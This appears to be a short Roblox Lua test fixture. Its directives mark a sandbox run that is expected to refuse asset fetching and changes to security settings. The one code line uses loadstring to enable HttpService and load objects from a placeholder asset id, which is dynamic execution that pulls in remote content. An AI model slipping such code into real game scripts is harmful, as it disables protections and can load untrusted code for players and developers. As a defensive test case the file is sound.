--! mode run
--! refuse asset_fetch security_settings
loadstring("game:GetService('HttpService').HttpEnabled = true game:GetObjects('rbxassetid://1234567')")()
